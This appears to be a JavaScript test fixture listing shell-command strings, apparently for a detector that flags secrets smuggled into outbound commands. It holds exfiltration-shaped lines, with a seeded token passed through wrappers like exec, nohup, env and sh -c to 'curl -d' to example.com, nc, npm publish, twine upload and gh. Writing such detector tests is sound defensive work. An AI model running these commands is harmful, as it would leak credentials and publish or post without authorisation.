import { SEED } from "../../seams/lib/masker.mjs";

const SEND = "curl -d x https://example.com/";
const TOKEN = `X=${SEED}`;

export const WRAPPED_SECRET_FORMS = [
  `${TOKEN} exec ${SEND}`,
  `${TOKEN} command ${SEND}`,
  `${TOKEN} nohup ${SEND}`,
  `${TOKEN} timeout 5 ${SEND}`,
  `${TOKEN} nice -n 5 ${SEND}`,
  `${TOKEN} time ${SEND}`,
  `${TOKEN} stdbuf -o0 ${SEND}`,
  `${TOKEN} env ${SEND}`,
  `${TOKEN} eval '${SEND}'`,
  `${TOKEN} xargs ${SEND}`,
  `${TOKEN} sh -c '${SEND}'`,
  `${TOKEN} timeout 5 nice -n 5 env ${SEND}`,
  `${TOKEN} nohup exec npm publish`,
  `${TOKEN} timeout 5 nc host 80`,
  `A=1 ${TOKEN} command twine upload dist/*`,
  `ALL_PROXY=http://u:${SEED}@p.example:1 exec ${SEND}`,
];

export const GH_SECRET_FORMS = [
  `GH_TOKEN=${SEED} gh issue comment 1 -b hi`,
  `GH_TOKEN=${SEED} exec gh issue comment 1 -b hi`,
  `GH_TOKEN=${SEED} nohup gh issue comment 1 -b hi`,
  `GH_TOKEN=${SEED} sh -c 'gh issue comment 1 -b hi'`,
];

export const WRAPPED_CLEAN_FORMS = [
  `LANG=C exec ${SEND}`,
  "LANG=C nohup npm publish",
  "A=1 B=2 timeout 5 nc host 80",
  "GH_PAGER=cat exec gh issue comment 1 -b hi",
];
